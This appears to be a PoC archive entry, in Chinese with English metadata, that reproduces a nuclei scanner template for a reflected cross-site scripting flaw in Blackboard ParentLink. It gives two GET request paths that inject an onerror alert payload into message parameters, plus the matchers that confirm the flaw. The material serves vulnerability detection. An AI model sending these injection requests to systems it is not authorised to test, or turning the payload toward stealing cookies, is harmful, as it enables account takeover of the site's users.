---
title: 'parentlink-xss: Blackboard - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Blackboard
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/parentlink-xss.yaml
biupoc_url: https://poc.biu.life/ti/NOzT_uEzLhNwHnee8VZc1FCfKy_T23k1Q_zUBfIsfFz3hPTTDBZ8klIB1fiYZqrPhAJmdO-sYLpXkFi_n86WePZ6Vjy-M87YTQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/parentlink-xss.yaml
- https://github.com/kyletimmermans/blackboard-xss/blob/master/CVE-2020-9008.md
- https://cxsecurity.com/issue/WLB-2006080004
- https://seclists.org/bugtraq/2008/Mar/335
---

# parentlink-xss: Blackboard - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NOzT_uEzLhNwHnee8VZc1FCfKy_T23k1Q_zUBfIsfFz3hPTTDBZ8klIB1fiYZqrPhAJmdO-sYLpXkFi_n86WePZ6Vjy-M87YTQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Blackboard
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Blackboard contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: parentlink-xss

info:
  name: Blackboard - Cross-Site Scripting
  author: r3naissance
  severity: high
  description: Blackboard contains a cross-site scripting vulnerability. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://help.blackboard.com/Community_Engagement/Administrator/Release_Notes
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 2
  tags: blackboard,parentlink,xss,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/main/blank?message_success=%3Cimg%20src%3Dc%20onerror%3Dalert(8675309)%3E'
      - '{{BaseURL}}/main/blank?message_error=%3Cimg%20src%3Dc%20onerror%3Dalert(8675309)%3E'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '<img src=c onerror=alert(8675309)>'
        part: body

      - type: word
        words:
          - "text/html"
        part: header

      - type: status
        status:
          - 200
# digest: 490a0046304402207571374db773f9097aa9256a14294917f20191244ae7ae4abfae5b1cc84845d402205fe7723b382345c92f7d04d44d2eeaa5d3387fc605a8616784b859baa843295e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_parentlink-xss-blackboard-cross-site-scripting.yaml`](../../pocs/2025/2025_parentlink-xss-blackboard-cross-site-scripting.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/parentlink-xss.yaml
- https://github.com/kyletimmermans/blackboard-xss/blob/master/CVE-2020-9008.md
- https://cxsecurity.com/issue/WLB-2006080004
- https://seclists.org/bugtraq/2008/Mar/335
